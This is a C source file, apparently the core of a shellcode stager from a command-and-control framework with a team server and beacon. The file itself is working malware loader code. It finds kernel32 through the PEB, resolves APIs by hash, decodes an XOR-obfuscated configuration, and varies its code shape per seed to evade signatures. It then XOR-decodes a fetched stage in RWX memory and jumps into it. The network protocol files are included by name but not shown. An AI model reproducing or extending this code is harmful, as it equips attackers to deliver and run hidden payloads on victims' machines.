/* stagers/core.c - the body every stager of ours is made of: the entry,
 * the configuration, the API lookup, the stage buffer and the hand-over to
 * the stage. The protocol (what fetches the stage) is the file included at
 * the end: stagers/build.py compiles this once per protocol and seed with
 * one STG_PROTO_* defined. The contract and the layouts are in stager.h.
 *
 * COFF self-containment - the same rules as udrl/ReflectiveLoader.c, and
 * stagers/build.py fails the build on a break of any of them:
 *   - NO string literals, NO static data: names are built on the stack from
 *     immediates, everything else is found by hash
 *   - NO CRT: __stosb / __movsb, never memset/memcpy-shaped loops, no 64-bit
 *     arithmetic on x86 (that is __allmul and friends), no switch (its jump
 *     table is absolute addresses in .text)
 *   - NO direct Win32 calls: every API is a pointer found at run time
 *   - only REL32 references inside the one code section
 *
 * The STG_S_* switches pick between equivalent shapes of the same code;
 * hashes.py sets them per seed (they exist so that two seeds do not differ
 * in their constants only), and no shape may change what the stager does. */

#include "stager.h"

STG_INLINE void stg_zero(void * d, unsigned long n) {
    __stosb((unsigned char *)d, 0, (STG_PTR)n);
}

/* ---- the hash (ASCII names, and UTF-16 module base names folded to lower
 * case) - stagers/hashes.py works it out the same way, step for step ---- */

STG_INLINE unsigned long stg_mix(unsigned long h, unsigned long c) {
#if STG_S_MIX == 0
    h = (h ^ c) * STG_H_MUL;
    return (h >> STG_H_ROT) | (h << (32 - STG_H_ROT));
#elif STG_S_MIX == 1
    h = (h >> STG_H_ROT) | (h << (32 - STG_H_ROT));
    return (h ^ c) * STG_H_MUL;
#elif STG_S_MIX == 2
    h ^= c;
    h += h << STG_H_ROT;
    return h ^ (h >> (32 - STG_H_ROT));
#else
    h = (h + c) * STG_H_MUL;
    return h ^ (h >> STG_H_ROT);
#endif
}

STG_INLINE unsigned long stg_hash_a(const char * s) {
    unsigned long h = STG_H_INIT;
    while (*s)
        h = stg_mix(h, (unsigned char)*s++);
    return h;
}

STG_INLINE unsigned long stg_hash_w(const unsigned short * s) {
    unsigned long h = STG_H_INIT;
    while (*s)
        h = stg_mix(h, (unsigned long)(*s++ | 0x20));
    return h;
}

/* ---- the API lookup: PEB -> Ldr -> InLoadOrderModuleList ---- */

STG_PTR stg_module(unsigned long want) {
    unsigned char * head = *(unsigned char **)(STG_PEB() + STG_PEB_LDR) + STG_LDR_INLOAD;
    unsigned char * cur = *(unsigned char **)head;
    while (cur != head) {
        void * base = *(void **)(cur + STG_LDR_DLLBASE);
        unsigned short * name = *(unsigned short **)(cur + STG_LDR_BASENAME);
        if (base != NULL && name != NULL && stg_hash_w(name) == want)
            return (STG_PTR)base;
        cur = *(unsigned char **)cur;
    }
    return 0;
}

/* The export whose name hashes to `want`. IMAGE_EXPORT_DIRECTORY - the
 * same table udrl/ReflectiveLoader.c reads:
 *   +0x14 NumberOfFunctions, +0x18 NumberOfNames, +0x1C AddressOfFunctions,
 *   +0x20 AddressOfNames, +0x24 AddressOfNameOrdinals. An RVA that falls
 *   inside the export directory is not a function but a forwarder, and is
 *   not followed: as in the loader, it counts as not found. (The one this
 *   meets in practice is kernel32's ExitThread - ntdll.RtlExitUserThread on
 *   Windows 10 19044 - and nothing here asks for it: a stager that did not
 *   get its stage returns its number instead of ending its thread.) */
void * stg_export(STG_PTR base, unsigned long want) {
    unsigned char * b = (unsigned char *)base;
    unsigned char * nth = b + *(unsigned long *)(b + 0x3C);
    unsigned long dir = *(unsigned long *)(nth + STG_EXPDIR);
    unsigned char * ed = b + dir;
    unsigned long lim = dir + *(unsigned long *)(nth + STG_EXPDIR + 4);
    unsigned long * names = (unsigned long *)(b + *(unsigned long *)(ed + 0x20));
    unsigned short * ords = (unsigned short *)(b + *(unsigned long *)(ed + 0x24));
    unsigned long * funcs = (unsigned long *)(b + *(unsigned long *)(ed + 0x1C));
    unsigned long n = *(unsigned long *)(ed + 0x18);
    unsigned long i, rva;
#if STG_S_WALK == 0
    for (i = 0; i < n; i++) {
#else
    for (i = n; i-- > 0; ) {
#endif
        if (stg_hash_a((const char *)(b + names[i])) != want)
            continue;
        rva = funcs[ords[i]];
        if (rva >= dir && rva < lim)
            return 0;
        return b + rva;
    }
    return 0;
}

/* ---- the configuration: the head behind the code, by its magics ---- */

/* The head is build.py's to place: right behind the code, on the first
 * four-byte boundary behind it counted from the code's first byte (the
 * team server only appends it). So the scan starts here, at that byte, and
 * not at the next address the machine would call aligned: where the blob
 * lies in memory is the launcher's doing - page-aligned for VirtualAlloc,
 * anything inside an EXE's image - and the head moves with it.
 *
 * It is READ where it lies and never written to: body byte i is the plain
 * byte XOR a byte of the key (key >> ((i & 3) << 3)) - the records' heads
 * (tag, reserved, length) as much as their values - and what comes out goes
 * into the struct: the numbers, and the strings into their buffers. The
 * Windows Executable stubs make the payload PAGE_EXECUTE_READ before its
 * thread starts, and the head is part of the payload (stager.h).
 *
 * Nothing of it is read in the clear. The body was decoded whole, in place,
 * before this; without that, a record's head read as it lies is not a head:
 * the first version of this (2026-12-07) took tag and length from it
 * unXORed, drew a tag of 0 and a length of 0x5A15, and every blob ran with
 * an empty host - from memory it could write to as well, which is what
 * said it was not the read-only page.
 *
 * The stores go one byte at a time through a volatile pointer. A plain copy
 * loop XOR a four-byte pattern is an idiom the compiler vectorises - zig's
 * clang did, into 64-84 bytes of shuffle masks in .rdata and relocations to
 * them, which is static data and not REL32 (build.py refused every blob) -
 * and nothing here is worth a table: the head is some 150 bytes. For the
 * same reason there is one call for the five strings, their buffers being
 * equal and in a row, and not a chain over the tag: that chain became a
 * jump table in .rdata (x86, three seeds of four).
 *
 * stg_text: `len` bytes from `src` XORed with `key` - the head's key turned
 * to where the record lies (stg_config), so that byte i of the value is
 * under key >> ((i & 3) << 3) - into dst, a NUL behind them. len is the
 * record's length, its NUL included; a full buffer (len == cap) is taken,
 * and the NUL goes on the last byte's place there. */
STG_NOINLINE int stg_text(char * dst, unsigned long cap, const unsigned char * src,
                          unsigned long len, unsigned long key) {
    volatile char * out = dst;
    unsigned long i;
    if (len > cap)
        return 0;
    for (i = 0; i < len; i++)
        out[i] = (char)(src[i] ^ (unsigned char)(key >> ((i & 3) << 3)));
    /* A record's NUL is its last byte. This one is behind what came out, for
     * a record that has none - and on the last byte's place when the buffer
     * is full: such a record is cut short by one byte, not left unterminated
     * and not written a byte past its buffer. (The bound was `len >= cap`
     * first: 512 bytes - 511 characters - were refused here and taken by
     * the Python and the Java.) */
    if (len == cap)
        len--;
    dst[len] = 0;
    return 1;
}

/* A number's record is two or four bytes, little-endian, and goes no further
 * than a load and the same turned key: value byte i lies four behind the
 * head's byte i, so it is under the same byte of the key. (It went through
 * stg_text into five bytes of scratch and was ORed together from those;
 * with the key turned per record that was a call and four ORs for what one
 * XOR does, 2026-12-07.) Nothing but two or four bytes is a number this
 * knows, and only what the record says it has is read. */
STG_INLINE int stg_config(struct stg * s, STG_PTR code) {
    unsigned long * q = (unsigned long *)code;
    unsigned long * top = (unsigned long *)(code + STG_SCAN);
    const unsigned char * body, * p, * e;
    unsigned long key, n, t, l, v, k, head;
#if STG_S_SCAN == 0
    while (q + 2 <= top && (q[0] != STG_MAGIC0 || q[1] != STG_MAGIC1))
#else
    while (q + 2 <= top && (q[1] != STG_MAGIC1 || q[0] != STG_MAGIC0))
#endif
        q++;
    if (q + 2 > top)
        return 0;
    n = q[2] & 0xFFFF;
    key = q[3];
    body = p = (const unsigned char *)(q + 4);
    e = p + n;
    while (p + 4 <= e) {
        /* A record's head is under the same XOR as its value: tag, reserved
         * and length are body bytes too. Four bytes in one load, under the
         * key turned by where in the body they lie - byte i from here is
         * under that key's byte i & 3, the head's and the value's alike */
        unsigned long turn = ((unsigned long)(p - body) & 3) << 3;
        k = (key >> turn) | (key << ((32 - turn) & 31));
        head = *(unsigned long *)p ^ k;
        t = head & 0xFF;
        l = (head >> 16) & 0xFFFF;             /* p[1] is reserved, 0 */
        if (l > (unsigned long)(e - p - 4))
            return 0;                           /* a head that does not hold together is none */
        if (t - STG_T_HOST < 5) {
            if (!stg_text(s->text + (t - STG_T_HOST) * STG_L_STR, STG_L_STR, p + 4, l, k))
                return 0;
        } else if (t - STG_T_PORT < 6) {
            v = 0;
            if (l == 4)
                v = *(const unsigned long *)(p + 4) ^ k;
            else if (l == 2)
                v = *(const unsigned short *)(p + 4) ^ (k & 0xFFFF);
            else
                return 0;
            s->num[t - STG_T_PORT] = v;
        }
        /* a tag of a protocol this stager does not speak is passed over */
        p += 4 + l;
    }
    return 1;
}

/* ---- the stage buffer ---- */

/* [0, fill + one chunk) may be written to. The whole buffer is reserved
 * when the first byte is needed and committed 64 KB at a time, so what is
 * RWX in the end is the stage and no more. A second commit of the same
 * range is nothing, so this is called before every read without counting. */
STG_INLINE int stg_commit(struct stg * s) {
    return s->VirtualAlloc(s->base, (s->fill + STG_CHUNK + STG_GRAN - 1) & ~(STG_GRAN - 1),
                           STG_MEM_COMMIT, STG_PAGE_RWX) != NULL;
}

/* The stage did not happen. The buffer goes if one was made, and the number
 * goes back up to stg_entry, which returns it: the launcher started us as
 * a thread, and the number is what that thread ends with. (No ExitThread:
 * it is a forwarder in kernel32 here, and a return is what the reflective
 * loader does when it has none either.) */
STG_NOINLINE unsigned long stg_fail(struct stg * s, unsigned long code) {
    if (s->base != NULL)
        s->VirtualFree(s->base, 0, STG_MEM_RELEASE);
    return code;
}

/* ---- the hand-over: decode the stage and call its first byte ---- */

STG_NOINLINE unsigned long stg_go(struct stg * s, unsigned char * stage) {
    unsigned long key, len, c;
    unsigned char * d = stage + 8;

    if (s->stg_mode != STG_M_RAW) {
        /* [key][length ^ key][words]; the length is bytes of plain stage:
         * a whole number of words, and no more than what arrived */
        if (d > s->base + s->fill)
            return stg_fail(s, STG_E_STAGE);
        key = *(unsigned long *)stage;
        len = *(unsigned long *)(stage + 4) ^ key;
        if ((len & 3) != 0 || d + len > s->base + s->fill)
            return stg_fail(s, STG_E_STAGE);
#if STG_S_LOOP == 0
        {
            unsigned long i;
            for (i = 0; i < len; i += 4) {
                c = *(unsigned long *)(d + i);
                c ^= key;
                key ^= c;
                *(unsigned long *)(d + i) = c;
            }
        }
#else
        {
            unsigned char * e = d + len;
            do {
                c = *(unsigned long *)d;
                c ^= key;
                key ^= c;
                *(unsigned long *)d = c;
                d += 4;
            } while (d < e);
            d -= len;
        }
#endif
        /* the stage is what the words became; raw, it is what was received -
         * the call below is to `stage`, never to d: a first version called
         * d in both modes, which in raw mode is eight bytes into the stage,
         * in the middle of its first instruction (the self-test's raw case) */
        stage = d;
    }
    /* a beacon never comes back from here; when something does (the
     * self-test's stage sums its own bytes and returns), the low byte of
     * what it returned rides along in the number */
    c = ((STG_STAGE)stage)(0);
    return stg_fail(s, STG_E_RETURN + (c & 0xFF));
}

/* ---- the entry: the prologue build.py puts in front of the code calls
 * this (stager.h says what it is on each architecture). One argument: where
 * the code begins. What comes back is what the thread ends with - which,
 * when the stage comes, is nothing the launcher ever sees ---- */

unsigned long stg_run(struct stg * s);      /* the protocol file, below */

__declspec(noinline) unsigned long __cdecl stg_entry(void * code) {
    struct stg s;

    stg_zero(&s, sizeof(s));
    if (!stg_config(&s, (STG_PTR)code))
        return STG_E_CONFIG;
    s.kern = stg_module(STG_H_KERNEL32);
    if (s.kern == 0)
        return STG_E_KERNEL32;
#if STG_S_WALK == 0
    s.VirtualAlloc = (STG_VALLOC)stg_export(s.kern, STG_H_VirtualAlloc);
    s.VirtualFree = (STG_VFREE)stg_export(s.kern, STG_H_VirtualFree);
#else
    s.VirtualFree = (STG_VFREE)stg_export(s.kern, STG_H_VirtualFree);
    s.VirtualAlloc = (STG_VALLOC)stg_export(s.kern, STG_H_VirtualAlloc);
#endif
    s.LoadLibraryA = (STG_LOADLIBA)stg_export(s.kern, STG_H_LoadLibraryA);
    if (s.VirtualAlloc == NULL || s.VirtualFree == NULL || s.LoadLibraryA == NULL)
        return STG_E_K32API;
    return stg_run(&s);
}

/* ---- the protocol ---- */

#if defined(STG_PROTO_HTTP)
#include "http.c"
#elif defined(STG_PROTO_HTTPS)
#define STG_SSL 1
#include "http.c"
#elif defined(STG_PROTO_DNS)
#include "dns.c"
#elif defined(STG_PROTO_PIPE)
#include "pipe.c"
#elif defined(STG_PROTO_BIND)
#include "bind.c"
#else
#error "no protocol: build.py defines one STG_PROTO_*"
#endif
